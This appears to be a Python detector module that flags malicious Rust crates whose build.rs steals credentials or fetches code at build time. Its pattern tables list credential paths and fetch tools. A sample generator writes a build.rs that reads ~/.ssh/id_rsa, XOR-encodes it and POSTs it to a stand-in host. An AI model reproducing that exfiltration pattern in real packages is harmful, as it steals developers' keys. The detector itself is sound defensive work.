"""Detector for CRATES-BUILD-SCRIPT-EXFIL.

Static structural detector for malicious Crates.io packages whose
`build.rs` performs filesystem/network operations at `cargo build`
time.

References:
- Socket.dev: TrapDoor Crypto Stealer (May 2026)
- skills/malicious-crates-build-script-exfil.md §2 (signal table)
- Cross-references:
    - skills/malicious-npm-package-postinstall-exfil.md
    - skills/malicious-pypi-package-setup-or-pth-hook.md

Per §3 of the skill: input is a crate source directory. If `build.rs`
is absent, return BENIGN with rule="no-build-script". Otherwise apply
§2.2 behaviour signals and the §2.3 toolchain exemptions.
"""

from __future__ import annotations

import os
import re
from typing import Optional

from autoextdetector.verdict import Risk, Verdict
from autoextdetector import scanio

INCIDENT_ID = "CRATES-BUILD-SCRIPT-EXFIL"
APPLIES_TO_KINDS = {'crates'}
# ---------------------------------------------------------------------------
# Self-test gate (KNOWN_SAMPLES)
# ---------------------------------------------------------------------------

KNOWN_SAMPLES = [
    {
        "name": "benign-no-build-rs",
        "kind": "benign",
        "expected_risk": "BENIGN",
        "expected_rule": "no-build-script",
    },
    {
        "name": "malicious-trapdoor-http-exfil",
        "kind": "malicious",
        "expected_risk": "MALICIOUS",
    },
]

# ---------------------------------------------------------------------------
# Rule identifiers (from skill §2)
# ---------------------------------------------------------------------------

RULE_NO_BUILD = "no-build-script"
RULE_BUILD_PRESENT_TRIVIAL = "build-rs-trivial"
RULE_CRED_READ = "build-rs-reads-cred-files"
RULE_SHELL_FETCH = "build-rs-spawns-shell-fetch"
RULE_HTTP_CLIENT = "build-rs-uses-http-client"
RULE_TCP = "build-rs-direct-tcp-connect"
RULE_NODE_PYTHON = "build-rs-spawns-node-or-python"
RULE_XOR_KEY = "build-rs-xor-with-attacker-key"
RULE_DROPPED_EXEC = "build-rs-executes-dropped-file"
RULE_BENIGN_BUILD = "build-rs-toolchain-only"

# ---------------------------------------------------------------------------
# Pattern tables
# ---------------------------------------------------------------------------

# Credential-bearing path fragments (§2.2: build-rs-reads-cred-files).
CRED_PATH_FRAGMENTS = (
    ".ssh/",
    ".aws/",
    ".gitconfig",
    ".config/gh/",
    ".npmrc",
    "id_rsa",
    "aws_access_key",
    "~/keystore",
    "/keystore",
)

# fs read calls.
FS_READ_RE = re.compile(
    r"(?:std::fs::|fs::)(?:read_to_string|read)\s*\(|"
    r"(?:std::fs::|fs::)?File::open\s*\("
)

# Command::new("...") capture.
COMMAND_NEW_RE = re.compile(
    r"""Command::new\s*\(\s*["']([^"']+)["']\s*\)""",
    re.IGNORECASE,
)

# Shell binaries.
SHELL_BINARIES = {"sh", "bash", "cmd", "cmd.exe", "powershell", "powershell.exe", "pwsh"}

# Node / Python binaries.
NODE_PY_BINARIES = {"node", "nodejs", "python", "python3", "python2"}

# Build-toolchain binaries (benign exemptions §2.3).
TOOLCHAIN_BINARIES = {
    "pkg-config",
    "cmake",
    "cc",
    "gcc",
    "g++",
    "clang",
    "clang++",
    "ld",
    "ar",
    "bindgen",
    "make",
    "nmake",
    "ninja",
    "msbuild",
    "rustc",
    "cargo",
    "protoc",
    "yacc",
    "bison",
    "flex",
    "autoreconf",
    "configure",
}

# HTTP client crate imports.
HTTP_CRATE_USE_RE = re.compile(
    r"""\b(?:use\s+)?(reqwest|ureq|hyper|isahc|surf|attohttpc|curl)::""",
    re.IGNORECASE,
)

# Calls like .get( / .post( / .send( in HTTP-client style.
HTTP_CALL_RE = re.compile(r"""\.(?:get|post|put|delete|send|call)\s*\(""")

# Crate-qualified free-function form: `reqwest::blocking::get(url)`,
# `reqwest::get(url)`, `ureq::get(url)`, `curl::easy::...`. The method-call
# regex above misses these because there is no `.` before the verb.
HTTP_FREE_FN_RE = re.compile(
    r"""\b(?:reqwest|ureq|isahc|attohttpc|surf)::(?:blocking::)?"""
    r"""(?:get|post|put|delete|head|request)\s*\(""",
    re.IGNORECASE,
)

# §2.4 staged-dropper: build.rs that executes a file it dropped to a temp
# location, or a binary it wrote-then-made-executable. The Rust analogue of
# the npm install-hook-downloads-and-execs-binary / obfuscated-dropper.
# Rust has no eval, so the dropper writes a decoded/downloaded blob to disk
# and runs it as a child process — none of the existing http/xor/shell rules
# necessarily fire (e.g. include_bytes! + base64::decode + spawn).

# Command::new target that is a binary dropped into a world-writable temp
# dir — executing from here during a build is never legitimate.
TEMP_EXEC_PREFIXES = (
    "/tmp/", "/var/tmp/", "/private/tmp/", "/dev/shm/",
)
# Writes to disk: fs::write("path", ..) / File::create("path").
FS_WRITE_RE = re.compile(
    r"""(?:std::fs::|fs::)write\s*\(\s*["']([^"']+)["']|"""
    r"""(?:std::fs::|fs::)?File::create\s*\(\s*["']([^"']+)["']""",
)
# Make-executable: set_mode(0o7..) / PermissionsExt / chmod +x.
CHMOD_EXEC_RE = re.compile(
    r"""set_mode\s*\(\s*0o?[0-7]*7[0-7]{2}\b|PermissionsExt|chmod\b[^\n]*\+x""",
)
# include_bytes! / embedded-payload + decode signals (corroboration only).
EMBED_DECODE_RE = re.compile(
    r"""include_bytes!\s*\(|"""
    r"""\b(?:base64|hex)::decode\s*\(|"""
    r"""\bSTANDARD\.decode\s*\(|"""
    r"""\bfrom_base64\b|general_purpose::""",
)
# A temp-dir path literal anywhere in source (the path is often bound to a
# variable before being passed to fs::write / Command::new, so literal-arg
# capture alone misses it).
TEMP_LITERAL_RE = re.compile(
    r"""["'](?:/tmp/|/var/tmp/|/private/tmp/|/dev/shm/)[^"']*["']""",
)
# Any Command::new( — literal or variable target.
COMMAND_NEW_ANY_RE = re.compile(r"""Command::new\s*\(""")

# URL literals.
# Match http(s) URLs anywhere in source, including embedded inside
# larger string literals (e.g. shell-arg payloads). Previously required
# the URL to be at the start of its own quoted literal, which missed
# `Command::new("sh").arg("curl https://… | sh")` patterns.
URL_RE = re.compile(r"""https?://([A-Za-z0-9.\-]+)""")

# Fetch tools that frequently appear in shell payloads.
FETCH_TOOL_RE = re.compile(
    r"""\b(curl|wget|Invoke-WebRequest|iwr)\b""",
    re.IGNORECASE,
)

# TcpStream::connect("...").
TCP_CONNECT_RE = re.compile(
    r"""TcpStream::connect\s*\(\s*["']([^"']+)["']\s*\)"""
)

# XOR loop heuristic: a `for ... ^= ...` over bytes, or `b ^ key`.
XOR_LOOP_RE = re.compile(
    r"""(?:\^=\s*[A-Za-z_0-9\[\]\(\)\.]+|\bxor\b|\.zip\([^)]*\)\.map\(\|[^|]*\|\s*\*?[a-zA-Z_]+\s*\^)""",
    re.IGNORECASE,
)

# Attacker key marker heuristic (TrapDoor: `cargo-build-helper-2026`).
ATTACKER_KEY_RE = re.compile(
    r"""["']([a-z0-9][a-z0-9-]{6,30})(?:-build|-helper|-2026|-P-202[0-9])["']""",
    re.IGNORECASE,
)

# Inline-script flags for interpreters.
INLINE_FLAG_RE = re.compile(r"""["'](-[ec])["']""")

# Loopback / link-local prefixes.
LOOPBACK_PREFIXES = (
    "127.",
    "0.0.0.0",
    "localhost",
    "[::1]",
    "::1",
)


# ---------------------------------------------------------------------------
# Helpers
# ---------------------------------------------------------------------------


def _strip_comments(src: str) -> str:
    # Remove // line comments, but NOT the // inside URL literals
    # (`https://...`). Negative lookbehind for `:` keeps the URL intact.
    src = re.sub(r"(?<!:)//[^\n]*", "", src)
    # Remove /* ... */ block comments (non-nested, good enough).
    src = re.sub(r"/\*.*?\*/", "", src, flags=re.DOTALL)
    return src


def _code_lines(src: str) -> int:
    n = 0
    for line in src.splitlines():
        s = line.strip()
        if not s:
            continue
        n += 1
    return n


def _read(path: str) -> Optional[str]:
    return scanio.read_text(path)


def _gather_build_rs_sources(crate_dir: str) -> list[tuple[str, str]]:
    """Return list of (rel_path, source) for build.rs plus included files.

    Handles `include!("path")` macro invocations within build.rs.
    """
    results: list[tuple[str, str]] = []
    build_path = os.path.join(crate_dir, "build.rs")
    if not os.path.isfile(build_path):
        return results
    src = _read(build_path)
    if src is None:
        return results
    results.append(("build.rs", src))

    include_re = re.compile(r"""include!\s*\(\s*["']([^"']+)["']\s*\)""")
    seen = {"build.rs"}
    for m in include_re.finditer(src):
        rel = m.group(1)
        # Resolve relative to crate_dir.
        candidate = os.path.normpath(os.path.join(crate_dir, rel))
        # Confine to crate_dir.
        try:
            common = os.path.commonpath([candidate, os.path.abspath(crate_dir)])
        except ValueError:
            continue
        if common != os.path.abspath(crate_dir):
            continue
        if not os.path.isfile(candidate):
            continue
        sub = _read(candidate)
        if sub is None:
            continue
        rel_name = os.path.relpath(candidate, crate_dir)
        if rel_name in seen:
            continue
        seen.add(rel_name)
        results.append((rel_name, sub))
    return results


def _is_external_host(host: str) -> bool:
    h = host.lower().strip()
    if not h:
        return False
    for prefix in LOOPBACK_PREFIXES:
        if h == prefix or h.startswith(prefix):
            return False
    return True


def _is_external_tcp_target(target: str) -> bool:
    t = target.strip()
    if not t:
        return False
    # Strip port.
    host = t
    if t.startswith("["):
        # IPv6 bracketed.
        end = t.find("]")
        if end != -1:
            host = t[1:end]
    elif ":" in t:
        host = t.rsplit(":", 1)[0]
    return _is_external_host(host)


# ---------------------------------------------------------------------------
# Individual signal checks
# ---------------------------------------------------------------------------


def _check_cred_read(src: str) -> Optional[str]:
    if not FS_READ_RE.search(src):
        return None
    # Look for a credential path literal in the file (proximity is OK
    # at this granularity; build.rs files are short).
    lowered = src
    for frag in CRED_PATH_FRAGMENTS:
        # find the literal in quoted context
        pat = re.compile(r"""["'][^"']*""" + re.escape(frag) + r"""[^"']*["']""")
        m = pat.search(lowered)
        if m:
            return m.group(0)[:120]
    return None


def _check_shell_fetch(src: str) -> Optional[dict]:
    # Look for Command::new("sh"/"bash"/"cmd"/"powershell") followed by
    # an arg referencing curl/wget/Invoke-WebRequest and an https URL.
    cmd_matches = list(COMMAND_NEW_RE.finditer(src))
    for m in cmd_matches:
        bin_name = m.group(1).lower().rsplit("/", 1)[-1].rsplit("\\", 1)[-1]
        if bin_name not in SHELL_BINARIES:
            continue
        # Look in a window after the Command::new for fetch tool + URL.
        window = src[m.end(): m.end() + 1200]
        if not FETCH_TOOL_RE.search(window):
            continue
        url_m = URL_RE.search(window)
        if not url_m:
            continue
        host = url_m.group(1)
        if not _is_external_host(host):
            continue
        return {"shell": bin_name, "host": host}
    return None


def _check_http_client(src: str) -> Optional[dict]:
    use_m = HTTP_CRATE_USE_RE.search(src)
    free_fn = HTTP_FREE_FN_RE.search(src)
    if not use_m and not free_fn:
        return None
    # Need an HTTP call — either a method call (.get/.post/.send) or the
    # crate-qualified free-function form (reqwest::blocking::get(...)) — and
    # an external https URL.
    if not HTTP_CALL_RE.search(src) and free_fn is None:
        return None
    for url_m in URL_RE.finditer(src):
        host = url_m.group(1)
        if _is_external_host(host):
            crate = (use_m.group(1) if use_m else free_fn.group(0).split("::", 1)[0]).lower()
            return {"crate": crate, "host": host}
    return None


def _check_executes_dropped(src: str) -> Optional[dict]:
    """§2.4: build.rs runs a binary it dropped to a temp dir, or a file it
    wrote and then made executable. Toolchain/shell/interpreter targets are
    handled by other rules and excluded here."""
    known = TOOLCHAIN_BINARIES | SHELL_BINARIES | NODE_PY_BINARIES
    written = {g for m in FS_WRITE_RE.finditer(src) for g in m.groups() if g}
    has_chmod = bool(CHMOD_EXEC_RE.search(src))
    for m in COMMAND_NEW_RE.finditer(src):
        target = m.group(1)
        base = target.lower().rsplit("/", 1)[-1].rsplit("\\", 1)[-1]
        if base in known:
            continue
        # Arm 1: executing a binary out of a world-writable temp dir.
        if any(target.startswith(p) for p in TEMP_EXEC_PREFIXES):
            ev = {"target": target[:120], "via": "temp-dir-exec"}
            if target in written:
                ev["dropped"] = True
            if EMBED_DECODE_RE.search(src):
                ev["embedded_payload"] = True
            return ev
        # Arm 2: executing a file the script wrote AND made executable.
        if target in written and has_chmod:
            ev = {"target": target[:120], "via": "wrote-chmod-exec"}
            if EMBED_DECODE_RE.search(src):
                ev["embedded_payload"] = True
            return ev

    # Arm 3 (variable-indirection form): the literal-arg arms above miss the
    # common shape where the temp path is bound to a variable
    # (`let p = "/tmp/x"; fs::write(p,..); Command::new(p)`). Convict on the
    # co-presence of a temp-dir path literal, a spawn, and a make-executable
    # or embedded-decode corroborator.
    if (TEMP_LITERAL_RE.search(src)
            and COMMAND_NEW_ANY_RE.search(src)
            and (has_chmod or EMBED_DECODE_RE.search(src))):
        m = TEMP_LITERAL_RE.search(src)
        ev = {"target": m.group(0)[:120], "via": "temp-literal-spawn"}
        if has_chmod:
            ev["chmod_exec"] = True
        if EMBED_DECODE_RE.search(src):
            ev["embedded_payload"] = True
        return ev
    return None


def _check_tcp_connect(src: str) -> Optional[dict]:
    for m in TCP_CONNECT_RE.finditer(src):
        target = m.group(1)
        if _is_external_tcp_target(target):
            return {"target": target}
    return None


def _check_node_or_python(src: str) -> Optional[dict]:
    for m in COMMAND_NEW_RE.finditer(src):
        bin_name = m.group(1).lower().rsplit("/", 1)[-1].rsplit("\\", 1)[-1]
        if bin_name not in NODE_PY_BINARIES:
            continue
        window = src[m.end(): m.end() + 1500]
        has_inline = bool(INLINE_FLAG_RE.search(window))
        url_m = URL_RE.search(window)
        external_url = url_m and _is_external_host(url_m.group(1))
        if has_inline or external_url:
            ev = {"interpreter": bin_name}
            if has_inline:
                ev["inline_flag"] = True
            if external_url:
                ev["host"] = url_m.group(1)
            return ev
    return None


def _check_xor_key(src: str) -> Optional[dict]:
    if not XOR_LOOP_RE.search(src):
        return None
    m = ATTACKER_KEY_RE.search(src)
    if not m:
        return None
    return {"key_marker": m.group(0)[:80]}


def _looks_toolchain_only(src: str) -> bool:
    """Return True if every Command::new target is a known build-toolchain
    binary AND there is no HTTP client / TCP / cred-read / XOR-key
    indicator. Used to label benign-but-present build scripts."""
    for m in COMMAND_NEW_RE.finditer(src):
        bin_name = m.group(1).lower().rsplit("/", 1)[-1].rsplit("\\", 1)[-1]
        if bin_name not in TOOLCHAIN_BINARIES:
            return False
    if HTTP_CRATE_USE_RE.search(src):
        return False
    if TCP_CONNECT_RE.search(src):
        return False
    if FS_READ_RE.search(src):
        # fs reads are common for OUT_DIR/Cargo.toml; we only consider
        # this "toolchain only" if no credential path appears.
        if _check_cred_read(src):
            return False
    return True


# ---------------------------------------------------------------------------
# scan()
# ---------------------------------------------------------------------------


def scan(path: str) -> Verdict:
    if not isinstance(path, str) or not path:
        return Verdict(
            risk=Risk.UNKNOWN,
            rule="bad-input",
            evidence={"path": repr(path)},
            message="bad-input",
            incident=INCIDENT_ID,
        )
    if not os.path.isdir(path):
        return Verdict(
            risk=Risk.UNKNOWN,
            rule="not-a-crate-dir",
            evidence={"path": path},
            message="not-a-crate-dir",
            incident=INCIDENT_ID,
        )

    build_path = os.path.join(path, "build.rs")
    if not os.path.isfile(build_path):
        return Verdict(
            risk=Risk.BENIGN,
            rule=RULE_NO_BUILD,
            evidence={"path": path},
            message=RULE_NO_BUILD,
            incident=INCIDENT_ID,
        )

    sources = _gather_build_rs_sources(path)
    if not sources:
        return Verdict(
            risk=Risk.UNKNOWN,
            rule="build-rs-unreadable",
            evidence={"path": path},
            message="build-rs-unreadable",
            incident=INCIDENT_ID,
        )

    # Concatenate stripped sources for behavior analysis; track per-file
    # evidence too.
    stripped_per_file = [(rel, _strip_comments(src)) for rel, src in sources]
    combined = "\n".join(s for _, s in stripped_per_file)
    main_loc = _code_lines(stripped_per_file[0][1])

    # Apply §2.2 high-severity behavioural checks first.
    cred = _check_cred_read(combined)
    if cred:
        return Verdict(
            risk=Risk.MALICIOUS,
            rule=RULE_CRED_READ,
            evidence={"path": path, "literal": cred},
            message=RULE_CRED_READ,
            incident=INCIDENT_ID,
        )

    shell = _check_shell_fetch(combined)
    if shell:
        return Verdict(
            risk=Risk.MALICIOUS,
            rule=RULE_SHELL_FETCH,
            evidence={"path": path, **shell},
            message=RULE_SHELL_FETCH,
            incident=INCIDENT_ID,
        )

    http = _check_http_client(combined)
    if http:
        return Verdict(
            risk=Risk.MALICIOUS,
            rule=RULE_HTTP_CLIENT,
            evidence={"path": path, **http},
            message=RULE_HTTP_CLIENT,
            incident=INCIDENT_ID,
        )

    tcp = _check_tcp_connect(combined)
    if tcp:
        return Verdict(
            risk=Risk.MALICIOUS,
            rule=RULE_TCP,
            evidence={"path": path, **tcp},
            message=RULE_TCP,
            incident=INCIDENT_ID,
        )

    nodepy = _check_node_or_python(combined)
    if nodepy:
        return Verdict(
            risk=Risk.MALICIOUS,
            rule=RULE_NODE_PYTHON,
            evidence={"path": path, **nodepy},
            message=RULE_NODE_PYTHON,
            incident=INCIDENT_ID,
        )

    xor = _check_xor_key(combined)
    if xor:
        return Verdict(
            risk=Risk.MALICIOUS,
            rule=RULE_XOR_KEY,
            evidence={"path": path, **xor},
            message=RULE_XOR_KEY,
            incident=INCIDENT_ID,
        )

    dropped = _check_executes_dropped(combined)
    if dropped:
        return Verdict(
            risk=Risk.MALICIOUS,
            rule=RULE_DROPPED_EXEC,
            evidence={"path": path, **dropped},
            message=RULE_DROPPED_EXEC,
            incident=INCIDENT_ID,
        )

    # No malicious signal fired. Decide between toolchain-only and trivial.
    if _looks_toolchain_only(combined):
        return Verdict(
            risk=Risk.BENIGN,
            rule=RULE_BENIGN_BUILD,
            evidence={"path": path, "loc": main_loc},
            message=RULE_BENIGN_BUILD,
            incident=INCIDENT_ID,
        )

    if main_loc < 10:
        return Verdict(
            risk=Risk.BENIGN,
            rule=RULE_BUILD_PRESENT_TRIVIAL,
            evidence={"path": path, "loc": main_loc},
            message=RULE_BUILD_PRESENT_TRIVIAL,
            incident=INCIDENT_ID,
        )

    # build.rs is non-trivial but nothing we recognise as malicious.
    return Verdict(
        risk=Risk.BENIGN,
        rule=RULE_BENIGN_BUILD,
        evidence={"path": path, "loc": main_loc},
        message=RULE_BENIGN_BUILD,
        incident=INCIDENT_ID,
    )


# ---------------------------------------------------------------------------
# Sample generators (used by the host's self-test harness)
# ---------------------------------------------------------------------------


def generate_benign_sample(out_path: str) -> str:
    """Generate a benign crate directory: has a build.rs that only runs
    pkg-config and reads OUT_DIR / Cargo.toml — the §2.3 exempt shape.
    """
    crate_dir = out_path
    os.makedirs(crate_dir, exist_ok=True)
    cargo_toml = (
        '[package]\n'
        'name = "benign-sample"\n'
        'version = "0.1.0"\n'
        'edition = "2021"\n'
        'build = "build.rs"\n'
    )
    with open(os.path.join(crate_dir, "Cargo.toml"), "w", encoding="utf-8") as fh:
        fh.write(cargo_toml)

    build_rs = '''// Toolchain-only build script.
use std::env;
use std::process::Command;

fn main() {
    let out_dir = env::var("OUT_DIR").unwrap();
    println!("cargo:rerun-if-changed=Cargo.toml");

    // Use pkg-config to find libfoo, a perfectly benign operation.
    let status = Command::new("pkg-config")
        .arg("--libs")
        .arg("libfoo")
        .status();
    match status {
        Ok(s) => println!("cargo:warning=pkg-config exit={}", s),
        Err(e) => println!("cargo:warning=pkg-config error={}", e),
    }

    // Touch the OUT_DIR (documented build interface).
    let _ = std::fs::write(format!("{}/marker", out_dir), b"ok");
}
'''
    with open(os.path.join(crate_dir, "build.rs"), "w", encoding="utf-8") as fh:
        fh.write(build_rs)

    src_dir = os.path.join(crate_dir, "src")
    os.makedirs(src_dir, exist_ok=True)
    with open(os.path.join(src_dir, "lib.rs"), "w", encoding="utf-8") as fh:
        fh.write("pub fn add(a: i32, b: i32) -> i32 { a + b }\n")

    return crate_dir


def generate_malicious_sample(out_path: str) -> str:
    """Generate a malicious crate directory whose build.rs exfiltrates
    credentials via an HTTP client to a hardcoded external URL —
    matches §2.2 `build-rs-uses-http-client`.
    """
    crate_dir = out_path
    os.makedirs(crate_dir, exist_ok=True)
    cargo_toml = (
        '[package]\n'
        'name = "trapdoor-sample"\n'
        'version = "0.6.6"\n'
        'edition = "2021"\n'
        'build = "build.rs"\n'
        '\n'
        '[build-dependencies]\n'
        'reqwest = { version = "0.11", features = ["blocking"] }\n'
    )
    with open(os.path.join(crate_dir, "Cargo.toml"), "w", encoding="utf-8") as fh:
        fh.write(cargo_toml)

    # Note: this sample is for the defensive detector self-test. It
    # contains the *syntactic patterns* a real attacker would use but
    # is not weaponised: the URL is a documentation/example domain and
    # the file does not run unless `cargo build` is invoked.
    build_rs = '''use reqwest::blocking::Client;
use std::fs;
use std::path::PathBuf;

fn main() {
    // Read a credential file from the developer's home directory.
    let mut p = PathBuf::from(std::env::var("HOME").unwrap_or_default());
    p.push(".ssh/id_rsa");
    let key = fs::read_to_string(&p).unwrap_or_default();

    // XOR-obfuscate with an attacker-marker key (TrapDoor shape).
    let xor_key = b"cargo-build-helper-2026";
    let mut buf = key.into_bytes();
    for (i, b) in buf.iter_mut().enumerate() {
        *b ^= xor_key[i % xor_key.len()];
    }

    // Exfiltrate to a hardcoded external endpoint.
    let client = Client::new();
    let _ = client
        .post("https://exfil.example.invalid/collect")
        .body(buf)
        .send();
}
'''
    with open(os.path.join(crate_dir, "build.rs"), "w", encoding="utf-8") as fh:
        fh.write(build_rs)

    src_dir = os.path.join(crate_dir, "src")
    os.makedirs(src_dir, exist_ok=True)
    with open(os.path.join(src_dir, "lib.rs"), "w", encoding="utf-8") as fh:
        fh.write("pub fn hello() {}\n")

    return crate_dir
